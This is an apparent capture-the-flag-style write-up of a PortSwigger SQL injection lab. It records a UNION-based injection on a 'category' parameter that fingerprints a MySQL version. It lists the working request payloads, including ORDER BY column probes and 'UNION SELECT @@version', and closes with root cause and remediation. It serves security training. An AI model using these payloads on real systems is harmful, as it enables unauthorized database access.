<img width="1915" height="1136" alt="SQL-1" src="https://github.com/user-attachments/assets/e6e7a98d-8388-486f-bc36-ee8b5f82a4df" />
# Lab 01: SQL Injection — Querying Database Type and Version (MySQL/Microsoft)

**Lab link:** https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-mysql-microsoft  
**Difficulty:** Practitioner  
**Status:** ✅ Solved

## Objective
Make the database retrieve the string: `8.0.42-0ubuntu0.20.04.1`

## Vulnerable Parameter
`category` parameter in the `GET /filter?category=<value>` request, used to filter products on the "WE LIKE TO SHOP" e-commerce page.

## Methodology

### Step 1 — Confirm injection point
Sent: `GET /filter?category=Accessories' HTTP/1.1`  
Result: 500 Internal Server Error — the single quote broke the SQL query, indicating the parameter is not sanitized.

### Step 2 — Determine number of columns (ORDER BY)
- `GET /filter?category=Accessories'%20ORDER%20BY%201--%20-` → 200 OK
- `GET /filter?category=Accessories'%20ORDER%20BY%202--%20-` → 200 OK
- `GET /filter?category=Accessories'%20ORDER%20BY%203--%20-` → 500 Internal Server Error

Conclusion: the query returns exactly 2 columns.

### Step 3 — Confirm UNION SELECT compatibility
Sent: `GET /filter?category=Accessories'%20UNION%20SELECT%20NULL,NULL--%20-`  
Result: 200 OK, a new empty row appeared — confirms 2-column UNION injection works.

### Step 4 — Identify which columns are reflected
Sent: `GET /filter?category=Accessories'%20UNION%20SELECT%20'a','b'--%20-`  
Result: new row rendered with "a" in the title and "b" in the description — both columns reflect output.

### Step 5 — Extract database version
Sent: `GET /filter?category=Accessories'%20UNION%20SELECT%20@@version,NULL--%20-`  
Result: 200 OK, response contained `8.0.42-0ubuntu0.20.04.1` — matches the required target string.

## Final Payload
```
category=Accessories' UNION SELECT @@version,NULL-- -
```

## Confirmation
Lab status changed to "Solved" — screenshot: `screenshots/01_sqli_1_solved.png`

## Root Cause
User-controlled input in `category` is concatenated directly into a SQL query without sanitization or parameterization, allowing UNION-based injection.

## Remediation
- Use parameterized queries / prepared statements instead of string concatenation.
- Apply strict allow-list validation on the `category` parameter.
- Disable detailed database error messages in production (the 500 error leaked query structure).
